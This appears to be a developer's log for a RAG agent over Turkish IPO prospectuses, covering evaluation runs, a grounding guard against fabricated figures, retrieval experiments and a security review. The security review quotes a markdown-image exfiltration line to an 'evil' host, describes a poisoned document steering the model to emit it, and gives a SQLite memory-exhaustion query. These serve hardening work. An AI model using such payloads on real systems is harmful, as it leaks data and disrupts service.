| Judge: unanswerable handled correctly | 10/10, 7/7 | 10/10, 7/7 |
| Avg model calls per question (held-out / original) | 2.05, 2.59 | 2.27, 2.73 |
| Guard fired / blocked | | 2 + 2 corrected, 0 blocked |

- (a) **Met.** The four drafts that fabricated (trap-02, h-trap-01, h-trap-05, plus the typo in mix-02)
  were each sent back once; in the three fabrication cases the model then called a tool and
  replaced the invented values with the database values (e.g. Mopaş 35 TRY, 57,330,000 shares,
  2,006,550,000 TRY, all equal to the database), which I checked against the database by hand.
- (b) **One flag on an answerable question, and it was a genuine catch:** mix-02's draft contained
  `898,560000` (missing comma); the correction turn wrote `898,560,000`. No answer was damaged;
  accuracy unchanged.
- (c) Cost: about +0.14 to +0.22 model calls per question, i.e. 2 extra calls per run of 22-37
  questions; latency was not re-measured.
- (d) Judge verdicts unchanged.

**What this does and does not show.** The guard removes unsupported *figures* from final answers
by construction; the measurement shows that this does not hurt correct answers on these 59
questions and that the model usually repairs a flagged draft by calling a tool. Limits:
- Only 4 guard events were observed; the "blocked" path (still unsupported after the correction)
  was never triggered by a real model, only by unit tests.
- It checks numbers only. A fabricated name, a fabricated claim, or a real number attached to the
  wrong company passes.
- The first model call of each question was replayed from the cache, so this is the same drafts
  re-checked, not a fresh sample of how often a model fabricates under the guard. The
  held-out set is no longer untouched: I have seen its failures.
- Figures on the stored UI example answers (made before the guard) were re-checked offline: all
  seven are clean.
- The README results table is from the run before the guard.

## 11. Stage 6: API, CI, Docker

### 11.1 API
- `POST /ask` and `GET /health` (`api.py`), sharing `Runtime.ask` and `collect_sources` with the UI.
  Input limits (1-1000 characters), a daily limit (429), one question at a time (a lock), a missing
  key is 503, a model failure 502 with a generic message (the cause is logged, not returned).
  `/health` reports whether a key is set, never its value; tests assert the response keys.
- Full tool output is not returned in `steps`, only the summary, to keep responses small and avoid
  shipping raw database rows or passages unasked.
- Verified with a real server process and one real question (correct answer, source, usage).

### 11.2 CI
- Before writing the workflow I ran its steps in a clean copy of the tracked files (no `.env`, no
  `data/processed`, frozen install): 344 passed, 4 skipped. The skipped tests are the ones that need
  the local database, by design.
- First GitHub run: green, 70 seconds. GitHub's public API was used to read the result because the
  `gh` CLI is not installed here.
- Known cost: on Linux the lock file includes about 39 NVIDIA/CUDA packages through PyTorch. The run
  was still fast thanks to the cache, but it is wasteful; a CPU-only torch would need a separate
  index and a change to the lock.

### 11.3 Docker (not built here)
- Docker is not installed on the development machine, so `docker compose up` was **not** run. The
  acceptance criterion cannot be claimed. What was done instead: every command of the Dockerfile and
  compose file (two-step `uv sync --frozen --no-dev`, `uvicorn`, `streamlit run`, both health-check
  URLs) was run outside Docker in a copy that contains only the files the Dockerfile copies. Result:
  both servers start without data or key, health checks return 200, `/ask` returns 503 with a clear
  message.
- Caught while writing it: `chown -R app:app /app` after installing the environment would copy
  the whole virtual environment (PyTorch included, gigabytes) into a new layer and double the image.
  It was removed; the app only writes to the mounted `data/processed` and to its home directory.
- Design choices: data is mounted, not baked in (not in the repository, keeps the image generic);
  models are cached in a volume; the UI and API are separate processes, so with both running two
  copies of the models load on first use (about 1 GB each) - tight on 8 GB.
- `ghcr.io/astral-sh/uv:latest` is not pinned to a version.

## 12. Grounding guard, part 2: names and wrong-company figures

The guard of section 10 only asked "does this figure appear in any source?". Two things pass it:
an invented name, and a real figure attached to the wrong company (§8.4 already noted the second).
Both are now checked in code (`src/kap_agent/grounding.py`), no model call.

### 12.1 What was built
- **Wrong-company figures.** Tool results are split into per-company pieces (a row or object belongs
  to the companies named in its short cells, e.g. ticker; nested parts inherit; long passage text is
  never scanned for names). The answer is read one sentence at a time; if a sentence names exactly one
  known company, each figure in it must be in that company's pool or in the pool of figures tied to no
  company (question, calculator results). A figure that exists only under another company is flagged.
- **Invented names.** Only company-shaped names are checked: capitalised words right before a
  company-form word ("Xyz Holding"), right after a cue word ("company Xyz"), and unknown all-caps
  4-6 letter words (tickers). Known companies are never flagged.
- Both go through the same path as the number check: one correction turn, then the fallback text.
  `AgentResult` gained `flagged_names` and `flagged_attributions`. The company list is attached to the
  tool registry (read from the database), so UI, API, CLI and eval all get it.

### 12.2 First version: far too many false alarms (caught by replaying stored conversations)
The first name check flagged every capitalised word in mid-sentence that no source contained. Replayed
offline over the 59 stored conversations it flagged table headers ("Arz Fiyatı", "Kaynak", "Offering
Terms"), section labels, and the known ticker GLRMK (the model had seen it in a tool description, not
in a tool result). That check would have blocked correct answers. It was narrowed to the shapes
above; precision was chosen over recall on purpose, because a blocked correct answer is worse than a
missed invented word. Two more defects found by unit tests: a sentence-initial ordinary word joined
the company-name run ("Aracı Alnus Holding"), and words of a known company's full name
("Mopaş Marketcilik Gıda ...") were flagged. A first company-form list also contained ordinary
nouns (Enerji): "Yeşil enerji yatırımları" was read as a company name; those were removed.

### 12.3 Offline replay (no Gemini call: only the disk cache is read, a cache miss stops the run)
Method: `run_agent` with the guard on, over the 37 original and 22 held-out questions, with a client
whose network call raises. A run that stops at call N after a final answer means the guard objected to
that answer (the correction prompt is new, so it is not cached).
- Prompt v1 (the prompt of the original runs): 54 of 59 conversations replayed to the end without any
  objection. 5 stopped at an objected final answer.
- Of those 5: 4 contain figures that appear in no source (the same no-tool-call fabrications found in
  §8.4 and §9, or the malformed "898,560000"); in 3 of them the name check also caught an invented
  intermediary (Alnus, Ahlatcı, İnfo Yatırım Menkul Değerler A.Ş.). The fifth, trap-03, was flagged only
  by the name check: the model declined a question about Ford Otosan and wrote the company's official
  name ("Ford Otomotiv Sanayi A.Ş.") from memory. That is consistent with the rule (every name must come
  from a tool result) but it is a harmless flag: a correction turn would be spent on a correct answer.
- **Wrong-company check: 0 objections on all stored real answers.** So it produced no false alarm there,
  and also no real catch: the real answers never mixed companies. Its evidence is the synthetic unit
  tests only.
- With the current prompt only 20 of 59 conversations are in the cache (the others were run with the
  older prompt), so that replay is partial; it added no new objection.

### 12.4 What this does not show
- Not re-measured live: whether the correction turn fixes name/attribution objections, and what the
  extra checks cost in model calls. A live eval run needs a separate approval to send questions and
  tool results to Gemini.
- Known blind spots (kept, documented in the code): an invented name with no company-form word or cue
  next to it; names at the start of a sentence; sentences naming two companies or none; pronouns
  ("that company"); a figure that two companies happen to share; a real name used for the wrong thing.
- Whole-name heuristics are language-specific (Turkish/English word lists).
- 20 new unit tests (tests/test_grounding_names.py); 368 tests in total.

### 12.5 Live run (approved: questions, tool results and answers sent to Gemini; no judge, no images)
Two things were run on both question sets, the guard now checking numbers, names and company pairing:
(a) with the current system prompt, (b) with the v1 prompt that the earlier eval runs used. The
comparison against the earlier runs is only clean for (b); the current prompt differs (rule 7), which
is a second variable.

| | 37 original | 22 held-out |
|---|---|---|
| (b) v1 prompt + new guard: code accuracy | 30/30 | 12/12 |
| (b) source hit / language | 30/30, 33/33 | 12/12, 20/20 |
| (b) answers fully grounded | 37/37 | 22/22 |
| (b) guard corrected / blocked | 3 / 0 | 2 / 0 |
| (b) avg model calls per question | 2.76 (old guard: 2.73) | 2.50 |
| (a) current prompt + new guard: code accuracy | 29/30 | 12/12 |
| (a) guard corrected / blocked | 1 / 0 | 1 / 1 |

- **The guard did not lower accuracy.** With the same prompt as before (b), nothing got worse.
- In (a), three questions got worse (rag-01 source hit, rag-06 language, rag-09 expected facts). The
  guard did not fire on any of them: they are fresh model generations under the current prompt, not a
  guard effect. It also shows how unstable a 37-question set is. Rule 7 (still unproven, §9) is the
  other variable; this run does not separate prompt effect from model variance.
- Guard events that were real: an invented intermediary name on the no-tool-call answers (Alnus,
  Ahlatcı, İnfo Yatırım Menkul Değerler A.Ş.), a malformed number ("898,560000"), invented dates.
  trap-03 (Ford Otosan) was corrected once because the model wrote the company's official name from
  memory: harmless, one extra model call.
- h-trap-05 was **blocked** in (a): after the correction turn the model again wrote dates
  (06.01.2025, 08.01.2025, 12.02.2025) that no source contains, so the user got the fallback text
  instead of a refusal of investment advice. The guard was right; the result is still a worse
  answer than a clean refusal.
- **Two false alarms of mine were found by this run, both fixed:** the cue word "company" made the
  label "Company Name:" flag "Name" (h-trap-01 was blocked until fixed); and I had put "Info" on the
  allow list, which hid the invented "İnfo Yatırım" broker (caught when the replay of h-trap-01 stopped
  reporting it). After both fixes the stored conversations replay as: h-trap-01 corrected, h-trap-05
  blocked.
- The wrong-company check again never fired on real answers (0 in all four runs); it is still
  evidenced only by unit tests.
- Not measured: the judge was not run (reference answers were not sent), so there is no judged
  accuracy for these runs. Result files: `eval/results/{original,heldout}_guard_v2.json` (a) and
  `*_guard_v2_v1prompt.json` (b). Per-run details are in `data/processed/eval/` (untracked).


## 13. A harder document question set (written, not yet run)

The first two sets are easy: 30 of 37 questions are answered from the database, and the five
document questions each have one clear passage. A 100 % score on them says little about the weak
part of the system (document search, §5 of the retrieval notes: hit@5 12/20). `eval/questions_docs_hard.jsonl`
(22 questions, built by `eval/build_docs_hard.py`) targets that part. Every answer needs the prospectus
text; none is in the database.

- **Method.** Topics were chosen by text search over the OCR pages (headcounts, auditors, dividend
  policy), then every expected value was read by hand on the cited page, not taken from the agent or
  retriever. Each question carries the quoted source line in its `note`. A review sheet for a human spot
  check is written to the untracked `data/processed/review/`.
- **What makes them hard:** one passage with several near-identical figures (Egeyapı: 80 at the end of
  2023, 30 at 30.09.2024, 18 at the prospectus date); company vs group totals (Akfen 198 vs 242, Destek
  Finans 51 / 74 / 21 / group 146); a figure in a noisy OCR table (Balsu Sakarya 340, Mopaş 2022 "3102");
  distractor figures next to the right one (Mopaş sales area 75.367 m² vs storage 32.500 m²); three
  documents for one answer (Eren Bağımsız Denetim audits Balsu, Egeyapı and Gülermak); a comparison
  across two prospectuses (dividend floors 20 % vs 15 %); calculations on two retrieved figures; English
  questions over Turkish text; three questions whose answer is not in the documents.
- **Found while writing:** the Mopaş auditor could not be found in the OCR text, so that company is left out
  of the Eren question (an answer that names it is not penalised); the OCR text has digit noise
  ("%517i" for 51 %, "m?" for m²), which is why every value was checked against the passage.
- **Known weaknesses of the set.** 22 questions is small. The `number` scorer only checks that the right
  figure appears, so an answer listing 80, 30 and 18 would pass dh-01. The figures are OCR text I read
  myself, so a misread digit is possible. dh-22 (absence) rests on a text search, which cannot prove absence.
- **Status:** first run in §13.1.

### 13.1 First run (approved: questions, retrieved passages and answers sent to Gemini; no judge)
`eval/results/docs_hard.json`, scored against the expected values as first written (before the fixes below).

**The run is incomplete.** The last five questions (dh-18 to dh-22: two calculations and all three
refusal traps) failed with `429 RESOURCE_EXHAUSTED`: the free-tier quota was used up by the earlier
runs of the same day. They are agent errors in the file, not agent failures; the headline numbers
in the JSON (code accuracy 15/19) wrongly count dh-18 and dh-19 as wrong. **Refusal on missing
document facts and the calculation questions are therefore still unmeasured.**

Of the 17 questions that were answered, read by hand (not just by the scorers):
- **14 correct**, with the right figure and a right source page (dh-01, 02, 03, 04, 07, 08, 09, 10,
  11, 12, 13, 14, 15, 17). That includes the headcount trap (dh-01: 80 / 30 / 18, answered 18) and the
  three-document auditor question (dh-14).
- **1 scorer pass that is not an answer (dh-05).** The agent printed the right table row
  ("Sakarya 327 335 257 340") but then said the exact Sakarya figure "cannot be verified". The number
  scorer passed it because 340 appears in the text. By hand it is a failure to commit. The scorers
  cannot see hedging; a judge or a human has to.
- **2 questions that were mine to fix (dh-06, dh-16).** Mopaş has two headcount series: Şirket alone
  (p14, p108: 3.255 at 30.09.2024) and Şirket + subsidiaries (p186-187: 3.319). The agent used the
  second, cited its page and said OCR was unverified; the first wording of my questions did not say
  which one. For dh-16 the consolidated figure is the like-for-like one with Balsu's 455 (which includes
  subsidiaries), so the agent's 7.29 was arguably better than my expected 7.15. dh-06 now asks for
  the Şirket-alone figure; dh-16 and dh-18 accept both series. dh-07 also lacked two valid source
  pages (p19, p212), added.
- Guard: corrected twice (dh-08, dh-10) because the answer wrote "30 September 2024" and the date's
  numbers were in no retrieved text; harmless, one extra call each. No answer was blocked.
- Not caused by retrieval: in 14 of 17 the right page was among the cited sources, which is better than
  the 12/20 hit@5 measured earlier, but the questions name the company and the topic explicitly and the
  set is small, so this is not a retrieval benchmark.
- Lesson for question writing: check for a second table before calling a value "the" answer.

**Next:** re-run dh-05, dh-06 and dh-18 to dh-22 once the daily quota has reset (done in 13.2).

### 13.2 Second run (approved: questions, retrieved passages and answers sent to Gemini; no judge, no images)
`eval/results/docs_hard_v2.json`: dh-05, dh-06, dh-16, dh-18 to dh-22 (8 questions, no quota errors this time).
Judged by reading the answers, not by the scorers.
- **dh-05 (Balsu, Sakarya): failed again.** Same hedge: it shows "Sakarya 327 335 257 340" and then says the exact figure
  "cannot be verified". Reproducible, so it is not run-to-run noise. A scorer pass would again be wrong.
- **dh-06: correct** (3.102, Sirket alone). It cites p186-187, while the Sirket-alone table is on p14/p108; I did not
  check how the source-page scorer treated this.
- **dh-16: acceptable** (3.319 / 455 = 7.29, both consolidated, both accepted).
- **dh-19: correct** (792 -> 1.158 = 46.21 %).
- **Refusal traps: 3 of 3 correct** (dh-20 Mopas 2019 headcount, dh-21 Balsu 2025 dividend per share, dh-22 Visne
  education breakdown). dh-20 needed one guard correction turn (the number "2021"), final answer clean. This is a
  small set of three, not a general refusal rate.
- **dh-18: the guard blocked a correct answer (false alarm).** Replayed from the disk cache (no network): the model's
  answer was right (2.972 -> 3.319 = 11.68 %, and it mentioned the other series, 12.05 %). The only flagged figure was
  **"31"**, from "December 31, 2021". The retrieved text has the date as "31.12.2021", which the number extractor
  reads as 31, 12, 2021 or as a date token; the English wording "December 31" produced a bare "31" that was
  not matched. After the correction turn the model wrote the date the same way again, so the user got the
  fallback text instead of a correct answer. Cost: 5 LLM calls and no answer.
  Same class as dh-08/dh-10 and the Balsu 2025 dates (h-trap-05): dates reformatted between Turkish and English.
  Not fixed yet; an idea (not tried) is to treat day/month/year parts of a date that is in the sources as backed.
- Overall, by hand, over both runs: 20 of 22 correct or acceptable (14 from the first run, dh-06, dh-16, dh-19 and
  the three refusal traps; 14 + 6 = 20). The two failures: dh-05 (hedged non-answer) and dh-18 (correct answer blocked by
  the guard). Small self-written set with explicit questions; not a retrieval benchmark.

### 13.3 Fix: dates written in words no longer trip the number guard
**Cause (confirmed by cache replay):** `extract_numbers` reads the source token "31.12.2021" as one number
(31122021), so day, month and year were never in the pool of backed values. An answer that wrote the same date in
words ("December 31, 2021") had an unbacked "31" and the guard blocked dh-18, a correct answer.

**Fix:** `numbers.date_parts` adds day, month and year of every numeric date (dd.mm.yyyy, dd/mm/yyyy, dd-mm-yyyy,
yyyy-mm-dd; day 1-31 and month 1-12 only) to the value pool (`value_pool` and `Evidence._add`). The scorers'
`extract_numbers` is unchanged. Three unit tests: the dh-18 case, a date not in the source is still flagged,
impossible dates add nothing. 372 tests pass.

**Check:** offline replay of dh-18 from the disk cache (no network, nothing sent to Gemini): grounding "ok" at the first
attempt instead of "blocked". This is a replay of the one failing case, **not** a new live evaluation; no other
question set was re-run with the fix.

**Side effect (known loosening):** day, month and year numbers are now backed by any numeric date in the sources. If an
answer invents a date whose day number matches a day in some source date (e.g. "30 June" when the sources contain
30.09.2024), the guard no longer notices. Full dates that are wholly absent are still caught only through their
other parts (usually the year or the day), so this is a trade of some recall for fewer false blocks on correct answers.

## 14. Chunk size experiment (local, nothing sent to Gemini)

**Question:** was the 800-character chunk size a good choice? It had been picked as a common starting value and never
tested. **Setup:** same OCR/vision text, three indexes (chunk size 400 / 800 / 1200 characters, overlap 15 % of the size,
never across a page), evaluated with `scripts/eval_retrieval.py` (20 page-level cases: fund-use and ownership pages,
TR and EN). Production setting = mmarco reranker, candidate pool 200. The 800 index is the existing one; the 400 and
1200 indexes were built in `data/processed/chroma_exp_*` (git-ignored).

| chunk size | chunks | build time | hit@5, no rerank | hit@5, rerank pool 200 | MRR, rerank pool 200 |
|---|---|---|---|---|---|
| 400 | 18,132 | 305 s | 7/20 | 12/20 | 0.42 |
| **800 (current)** | 9,750 | n/a (built earlier) | 6/20 | 12/20 | **0.51** |
| 1200 | 6,695 | 2,007 s | 8/20 | 12/20 | 0.42 |

**Reading:** with the production setting all three sizes find the right page in the same 12 of 20 cases. The only
difference is MRR (0.51 vs 0.42), which moves with a single query changing rank, on 20 queries. Without the reranker the
spread is 6-8 of 20, also one or two queries. **No evidence that another size is better; no evidence that 800 is better
either.** Keeping 800.

**Limits (important):**
- 20 cases, 3 ownership questions only; page-level hit (is the right *page* in the top 5), so it does not measure
  whether a small chunk loses context inside the page, which is the actual worry about small chunks.
- The candidate pool of 200 had been chosen on these same queries (see 5.6), so the 800 index is slightly favoured.
- The hit rate stays at 12 of 20 whatever the size, so chunk size is not what limits retrieval here. The English
  ownership queries find nothing at any size (0 of 3), and English fund-use is 3-4 of 7.
- Build time of the 1200 index was 6.5x the 400 one although it holds fewer chunks; probably longer texts per embedding
  batch plus memory pressure on 8 GB (not investigated).
- Answer quality (does the agent answer better) was not measured; that needs Gemini calls.

**Code change for the experiment:** `iter_chunks` and `scripts/build_index.py` take a chunk size (`--chunk-chars`); defaults unchanged.

## 15. Would neighbour expansion help? (local measurement, nothing sent to Gemini)

**Idea:** when retrieval returns chunk 2 of a paragraph, also show chunks 1 and 3 of the same page. Nothing like it exists
in the code (only the 120-character overlap). **Measurement** (`scripts/eval_neighbors.py`): for the hard document questions
with a single expected figure that is printed on a cited page, search with the production setting (hybrid + reranker, pool
200, filtered to the cited company, the *question text* as the query) and check whether the figure is in the text of the
top-5 chunks, and if not, whether it is in a +-1 neighbour of one of them (same company and page).

| result | questions |
|---|---|
| questions measured (figure printed on a cited page) | 10 |
| figure already in the top-5 text | 6 |
| figure only in a neighbour chunk | 2 (dh-04, dh-10) |
| in neither | 2 (dh-02, dh-19) |
| text shown per question | ~3,640 chars; neighbours would add ~3,920 (more than double) |

**Reading:** on this sample neighbours would have rescued 2 of 10 questions, at the cost of roughly doubling the text sent
to the model (quota and noise). It is a real but modest signal, not a measured improvement of answers.

**Limits, stated plainly:**
- Only 10 questions qualify, so 2 of 10 could easily be 0 or 4 on another sample.
- The query is the question text; the agent writes its own queries (often better), so real misses may be fewer.
- "The figure is in the text" is a weak test: a small number such as 18 occurs in many chunks, and the 0.5 % tolerance can
  match unrelated figures (dh-19's computed 46.21 % was accepted as "printed on a page" by a coincidental near value, so
  that row says nothing). dh-02 and dh-06 had the cited page missing from the top 5 (dh-06 matched a figure elsewhere).
- It shows potential gain only; whether the answer gets better, or worse from noise, needs Gemini calls.

**Decision:** nothing implemented. If done, restrict neighbours to the same page and company and add them after
reranking, only for the best 1-2 hits to keep the added text small.

### 15.1 CI broke on the commit that added the script (my mistake)
`scripts/eval_neighbors.py` had one line over 100 characters; the CI lint step failed on `fb03202` and `ef7cb77`
(`91e2b00` and earlier were green). I had believed ruff was clean because my check filtered the output with `grep` and
hid the error. Fixed by splitting the line. Lesson: run the exact CI commands (`ruff check .`, `ruff format --check .`,
`pytest -q`) and read their last line, not a filtered view.

## 16. Where retrieval misses happen (local, nothing sent to Gemini)

`scripts/analyze_retrieval_misses.py` re-runs the 20 page-level cases of `scripts/eval_retrieval.py` (production search:
hybrid, mmarco reranker, pool 200) and records the rank of the first expected page before and after reranking.

| outcome | cases |
|---|---|
| expected page in the top 5 after reranking | 12/20 |
| in the 200 candidates, but ranked 6-200 after reranking | 8/20 |
| **not among the 200 candidates** | **0/20** |

All 8 misses are candidate-but-ranked-low (after-rerank ranks 6, 6, 7, 7, 19, 67, 68, 90); 6 of them are English queries;
the other 2 are Turkish ownership queries (AKFIS rank 7, VSNMD rank 6, just outside the top 5). Reranking, counted from the table: moved the expected page up in 13 of 20 cases (for example BALSU EN 73 -> 1, MOPAS
owners TR 30 -> 1, MOPAS owners EN 124 -> 6), left it unchanged in 5 (all already at rank 1) and moved it down in 2
(AKFIS owners TR 3 -> 7, DSTKF fund use EN 61 -> 68).

**This corrects an earlier guess.** I had suggested (marked as a guess) that OCR quality or the first stage limits
retrieval, and that a reranker "cannot rescue" a page that is not a candidate. On these 20 cases the first stage always
finds the page within 200; what fails is the ordering. So a better reranker or a better query is the lever here, not more
candidates (earlier sections: a larger reranker gave the same ranking as the small one on a 20-query check, 5.6, which
fits with the ordering being hard for these ownership and English cases).

**Limits:** 20 cases, 3 ownership questions only; expected pages are counted with a +-1 page (fund use) or +-2 page
(ownership) tolerance, which is lenient; a page in the pool says nothing about the *chunk* that carries the figure; the
queries are our own fixed phrasings, not what the agent writes (it writes its own Turkish queries, usually better).
Nothing was changed in the code.

## 17. Scorer fix: answers that find the figure but decline to commit (hedges)

**Problem (13.1, 13.2):** the `number` scorer only checks that the expected figure appears in the answer, so dh-05 passed
although the answer ended with "the exact figure cannot be verified".

**Change:** `scoring.is_hedged(answer)` looks for phrases that say a figure cannot be verified or determined (Turkish and
English; folded text). The ordinary OCR disclaimer ("doğrulanmadı", "unverified") is deliberately not a hedge, since
those answers do state the figure. `QuestionScore.hedged` is set for questions that have an answer (not refusal traps),
and `aggregate()` lists them as `hedged_answerable`. `code_correct` is unchanged, so earlier runs stay comparable;
a question can be code-correct and hedged at the same time and then needs a human look.

**Check on stored data:** applied to the 149 distinct answers stored under `data/processed/eval/*/results.jsonl`
(all runs so far): exactly 1 flagged, dh-05, and that one is a true hedge. None of the ordinary disclaimers and none of the
refusals were flagged. 3 new tests (positives from the real dh-05 text, negatives from real disclaimers, and the runner
flag including the "not on traps" rule). 375 tests pass.

**Limits:** a phrase list, so another wording ("I was unable to find a firm number") is missed, and the check says
nothing about *wrong* answers. Recall is unknown: I only know that nothing else in the 149 answers contained these phrases,
not that no other hedge exists. It measures that dh-05 type failures are now visible in the scorecard; it does not make the
agent commit to the figure (that needs a prompt or model change and a Gemini run, not done).

## 18. Security review (2026-12-24)

Manual review of the tools, API, MCP server, UI, Docker/CI files and dependencies. Scope
limits: no penetration test, no review of Streamlit/FastAPI internals, Docker never built.

**Found and fixed**
- `run_sql` memory exhaustion (real, reproduced). The 5 s time limit cannot interrupt a single
  SQL function call, so `SELECT length(hex(zeroblob(300000000)))` allocated a 600 MB value
  (process peak ~1 GB). Fix: `SQLITE_LIMIT_LENGTH` = 1 MB per value and `SQLITE_LIMIT_SQL_LENGTH`
  = 10 kB. The same queries now fail with "A value in this query is too large" at ~24 MB.
  `printf('%.*c', 200000000, 'a')` returns NULL under the limit instead of allocating.
- `calculate` accepted non-finite numbers (`1e999` parses to infinity; `0*1e999` gave NaN).
  Now rejected. Correctness issue more than a security one.
- Daily quota counter: non-atomic write (a crash could leave a corrupt file, which the reader
  treats as 0) and lost updates between threads. Now written atomically under a lock.
- Markdown image exfiltration: model answers and PDF quotes were rendered with `st.markdown`,
  and a markdown image such as `![](https://evil/?q=...)` is fetched by the browser by itself.
  A poisoned document could make the model emit one. Images, reference definitions and
  resource-loading HTML tags are now stripped (`ui/sanitize.py`). Links still render (they need
  a click); raw HTML is not enabled. The corpus is our own nine prospectuses, so the practical
  risk was low.
- `docker-compose.yml` published the unauthenticated API (and the UI) on all interfaces; ports
  are now bound to 127.0.0.1. Dockerfile pins the uv image to the local version (0.13.12).
  Not verified: that this image tag exists (Docker is not installed here).

**Checked, no problem found**
- No `eval`/`exec`/`pickle`/`shell=True`. The two `subprocess` calls use fixed argument lists
  (tesseract with PNG on stdin; `git rev-parse`). The calculator is an AST whitelist.
- SQL: read-only URI + `query_only` + authorizer + single statement + SELECT/WITH check.
- Secrets: key only in `.env`; git history and tracked files scanned (key, `AIza...`, GitHub and
  other token patterns, private key headers): clean. No home paths or email in tracked files.
  Informational: commit author email is the owner's public GitHub address.
- CI: `permissions: contents: read`, no secrets used.

**Known, not fixed**
- Dependency audit (`pip-audit`, 14 findings in chromadb 1.5.9, orjson 3.13.0, pillow 13.0.0,
  none with a fixed version published yet). My assessment, not proven: chromadb items concern
  its HTTP server / auth provider / `trust_remote_code` API, and we use the embedded local
  client only; orjson items need attacker-controlled memoryviews or colliding keys that we do
  not feed it; the pillow item is `ImageMath` on a crafted TIFF, which we never call. Re-run
  the audit when new versions appear.
- The API has no authentication. It is meant for local use; the global 40/day cap bounds the
  Gemini spend. Do not expose it publicly with a key configured.
- Quota is per day across all visitors and per session; a visitor can reset the session limit
  by reloading (known exercise from earlier).
- GitHub Actions are pinned by tag, not commit SHA.
